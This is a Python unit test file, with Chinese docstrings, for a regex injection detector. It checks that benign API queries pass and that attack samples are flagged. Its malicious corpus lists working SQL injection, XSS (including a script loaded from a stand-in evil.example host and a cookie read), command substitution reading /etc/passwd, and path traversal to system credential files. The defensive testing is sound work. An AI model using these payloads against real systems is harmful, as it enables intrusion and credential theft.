"""Story 7-3 — 正则注入检测器单元测试（高置信特征、零误报、线性复杂度）。

覆盖：良性语料零检出；恶意语料四类（sql / xss / command / path_traversal）各至少 3 条必检出且类型正确、
severity 取 high；超长输入的证据截断至 200 字符；首个命中即返回；线性性行为锁（16 KiB 对抗串最小耗时 < 50 ms，
且与 4 KiB 的最小耗时之比 < 8——取最小值而非中位数：并行测试的抢占尖峰只抬高分子）。
编码变体的解码由接口层适配器完成，检测器只匹配已解码的目标。
"""

from __future__ import annotations

import asyncio
from time import perf_counter

import pytest

from src.domain.ports.injection_detector import InjectionDetectorPort
from src.domain.value_objects.api_security_result import InjectionDetectionResult

# 合法形态的 JWT 样本（HS256、任意测试密钥签发，除形态外无任何用途）——请求携带令牌不得被误判为注入
_SAMPLE_JWT = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.oGNL0T_d6KV7v2PjF6cD8qVim5SX6ZBcKAQ-jloI-DA"  # pragma: allowlist secret

_BENIGN_TARGETS = (
    "/api/v1/documents/550e8400-e29b-41d4-a716-446655440000",
    "/api/v1/documents?created_after=2026-12-05T10:00:00%2B08:00",
    "/api/v1/search?q=战略规划 # 第三季度 &sort=updated_at",
    "/api/v1/search?q=%E6%88%98%E7%95%A5%E8%A7%84%E5%88%92%20%23%20%E7%AC%AC%E4%B8%89%E5%AD%A3%E5%BA%A6",
    "/api/v1/search?q=range--2025--2026&sort=updated_at",
    "strategy=``BLM``+model&note=`competitive advantage`",
    "filename=report_2026-Q4_final.pdf&path=/archive/2026",
    "q=it's+the+board's+decision+and+the+team+agreed",
    "token=" + _SAMPLE_JWT,
    "ua=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "q=100%25+completion+rate+at+50%_discount",
    "q=a_and_b_or_c_without_equals",
    "q=selective+reunion+of+teams",
    "q=javascript_tips_for_beginners&lang=en",
    "q=onboarding=new+hires",
    "q=price>=100&discount<=20",
)

_MALICIOUS_TARGETS = (
    ("sql", "' OR 1=1"),
    ("sql", "' OR 'a'='a"),
    ("sql", "1' AND '1'='1"),
    ("sql", "UNION SELECT username, password FROM users"),
    ("sql", "UnIoN AlL SeLeCt null,null,null"),
    ("sql", "'; DROP TABLE users; --"),
    ("sql", "1; WAITFOR DELAY '0:0:5'"),
    ("xss", "<script>alert(document.cookie)</script>"),
    ("xss", "<SCRIPT SRC=http://evil.example/x.js></SCRIPT>"),
    ("xss", "<img src=x onerror=alert(1)>"),
    ("xss", "<body onload='alert(1)'>"),
    ("xss", '<a href="javascript:alert(1)">click</a>'),
    ("xss", '<a href="JaVaScRiPt:alert(1)">click</a>'),
    ("command", "$(id)"),
    ("command", "$(cat /etc/passwd)"),
    ("command", "echo $(whoami)"),
    ("path_traversal", "../../../etc/passwd"),
    ("path_traversal", "....//....//etc/passwd"),
    ("path_traversal", "..\\..\\windows\\system32\\config\\sam"),
)

_ADVERSARIAL_PAYLOADS = {
    "quotes": "'",
    "spaces": " ",
    "percents": "%",
    "dollar-paren": "$(",
    "script": "<script",
}
_SIZES = (4096, 16384)
_REPETITIONS = 15
_LINEAR_TIME_LIMIT_SECONDS = 0.05
_LINEAR_RATIO_LIMIT = 8


def _detector() -> InjectionDetectorPort:
    """构造检测器."""
    from src.infrastructure.security.injection_detector_impl import RegexInjectionDetector

    return RegexInjectionDetector()


async def _inspect(targets: tuple[str, ...]) -> InjectionDetectionResult:
    """对目标串做一次检视."""
    return await _detector().inspect(targets)


class TestBenignCorpus:
    """良性语料零检出."""

    @pytest.mark.parametrize("target", _BENIGN_TARGETS)
    async def test_benign_target_is_not_detected(self, target: str) -> None:
        """UUID / ISO 时间 / 含 # 与 -- 的中文查询串 / 行内代码 / 撇号自然语言 / base64url / UA / 百分号."""
        result = await _inspect((target,))
        assert result.detected is False, f"误报: {target!r} -> {result}"
        assert result.injection_type == ""
        assert result.severity == "medium"
        assert result.original_input == ""

    async def test_empty_targets_are_not_detected(self) -> None:
        """空目标元组不检出."""
        result = await _inspect(())
        assert result.detected is False

    async def test_empty_string_is_not_detected(self) -> None:
        """空串不检出."""
        result = await _inspect(("",))
        assert result.detected is False


class TestMaliciousCorpus:
    """恶意语料必检出且类型正确."""

    @pytest.mark.parametrize(("injection_type", "target"), _MALICIOUS_TARGETS)
    async def test_malicious_target_is_detected_with_type(self, injection_type: str, target: str) -> None:
        """四类恶意语料检出：detected、injection_type、severity=high、original_input 为原文、sanitized_input 为空."""
        result = await _inspect((target,))
        assert result.detected is True, f"漏报: {target!r}"
        assert result.injection_type == injection_type
        assert result.severity == "high"
        assert result.original_input == target
        assert result.sanitized_input == ""

    async def test_first_hit_across_targets_wins(self) -> None:
        """按目标顺序检视，首个命中的目标决定结果."""
        result = await _inspect(("/api/v1/documents", "<script>alert(1)</script>", "' OR 1=1"))
        assert result.detected is True
        assert result.injection_type == "xss"
        assert result.original_input == "<script>alert(1)</script>"

    async def test_payload_embedded_in_longer_target_is_detected(self) -> None:
        """载荷嵌在更长的目标串里同样检出."""
        result = await _inspect(("/api/v1/search?q=report&callback=" + "x" * 500 + " UNION SELECT 1",))
        assert result.detected is True
        assert result.injection_type == "sql"


class TestEvidenceTruncation:
    """超长输入的证据截断至 200 字符."""

    async def test_original_input_is_truncated_to_200_characters(self) -> None:
        """命中目标长于 200 字符时，original_input 截断到恰 200 字符."""
        target = "x" * 150 + "<script>alert(1)</script>" + "y" * 500
        result = await _inspect((target,))
        assert result.detected is True
        assert len(result.original_input) == 200
        assert result.original_input == target[:200]


class TestLinearComplexity:
    """线性性行为锁：对抗串不得触发超线性回溯."""

    @pytest.mark.parametrize("name", sorted(_ADVERSARIAL_PAYLOADS))
    def test_adversarial_payload_stays_linear(self, name: str) -> None:
        """每个尺寸重复 15 次取最小值：16 KiB < 50 ms，且 16 KiB ÷ 4 KiB < 8."""
        unit = _ADVERSARIAL_PAYLOADS[name]
        detector = _detector()
        minima: dict[int, float] = {}
        loop = asyncio.new_event_loop()
        try:
            for size in _SIZES:
                target = (unit * (size // len(unit) + 1))[:size]
                best = float("inf")
                for _ in range(_REPETITIONS):
                    started = perf_counter()
                    loop.run_until_complete(detector.inspect((target,)))
                    best = min(best, perf_counter() - started)
                minima[size] = best
        finally:
            loop.close()
        assert minima[16384] < _LINEAR_TIME_LIMIT_SECONDS, f"{name}: 16 KiB 最小耗时 {minima[16384]:.4f}s"
        ratio = minima[16384] / minima[4096]
        assert ratio < _LINEAR_RATIO_LIMIT, f"{name}: 耗时比 {ratio:.2f}"
